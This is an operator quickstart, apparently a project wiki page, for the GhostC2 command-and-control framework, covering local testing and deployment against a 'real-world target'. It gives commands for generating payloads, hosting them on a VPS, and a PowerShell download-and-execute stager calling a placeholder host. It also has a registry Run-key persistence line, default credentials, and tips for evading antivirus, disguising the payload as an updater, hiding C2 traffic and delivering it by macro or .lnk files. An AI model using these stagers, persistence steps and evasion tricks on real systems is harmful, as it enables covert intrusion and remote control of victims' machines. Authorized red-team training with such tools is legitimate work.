# ⚡ Operator Quickstart

This guide summarizes how to run GhostC2 locally and deploy it against a real-world target. Use it as a field reference for red team operations and lab testing.

---

## 🧪 LOCAL TESTING (Lab or Development Mode)

### ✅ 1. Start the C2 Server

```bash
cd GhostC2/server
python3 app.py
```

Server starts at:

```
http://localhost:8080
```

Ddefault Login credentials:

- **Username:** `admin`
- **Password:** `ghostpass123`

---

### ✅ 2. Generate a Payload

```bash
python tools/generate_payload.py --exe
```

Creates `.py` and `.exe` in `builds/`.

---

### ✅ 3. Run the Agent

On your own system or a test VM:

```bash
python builds/ghost_payload_<timestamp>.py
```

or

```bash
./builds/ghost_payload_<timestamp>.exe
```

---

### ✅ 4. Use the Console

Visit:

```
http://localhost:8080/console
```

- Select an agent
- Send commands (`whoami`, `ipconfig`, etc.)
- View live output

---

## 🌍 DEPLOYMENT TO A REAL TARGET

### ✅ 1. Setup a Public VPS

Provision Ubuntu, then:

```bash
git clone https://github.com/wolfwashere/GhostC2.git
cd GhostC2
pip3 install flask flask-login flask-socketio eventlet
cd server
python3 app.py
```

Use `tmux` or a reverse proxy (Nginx) for persistence and stealth.

---

### ✅ 2. Host Your Payload

Upload the `.exe` to your server:

```bash
scp builds/ghost_payload.exe user@your.vps.ip:/var/www/html/builds/
```

Accessible at:

```
http://your.vps.ip/builds/ghost_payload.exe
```

---

### ✅ 3. Use a Stager

#### PowerShell:

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://your.vps.ip/stagers/payload_stager.ps1')
```

#### Batch:

```bat
@echo off
powershell -Command "IEX (New-Object Net.WebClient).DownloadString('http://your.vps.ip/stagers/payload_stager.ps1')"
```

---

### ✅ 4. Add Persistence (Optional)

```powershell
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v ghostsvc /d "%APPDATA%\ghostsvc.exe"
```

---

### ✅ 5. Command & Control

Visit:

```
http://your.vps.ip:8080/console
```

- View agent beacons
- Submit commands
- Get results in real time

---

## 🛡️ Pro Tips

| Task                    | Tip                                                                 |
|-------------------------|----------------------------------------------------------------------|
| Avoid AV                | Use `--exe` builds with obfuscation and `--noconsole`                |
| Stay persistent         | Combine with Scheduled Task or Registry key                         |
| Blend on disk           | Rename to `chromeupdater.exe`, `update.exe`, etc.                   |
| Blend on network        | Serve C2 behind HTTPS with Nginx + domain (e.g., `cdn.domain.com`)  |
| Deliver stealthily      | Use `.docm` macro, `.lnk`, or compressed `.zip` payloads            |

---

## ⚠️ LEGAL NOTICE

GhostC2 is for **authorized red team and educational use only**. Unauthorized use is illegal and unethical.

---

## 🔁 Related Pages

- [Getting Started](./Getting-Started)
- [Payload Generation](./Payload-Generation)
- [Stagers](./Stagers)
- [Operator Console](./Operator-Usage)
- [Deployment Tips](./Deployment-Tips)
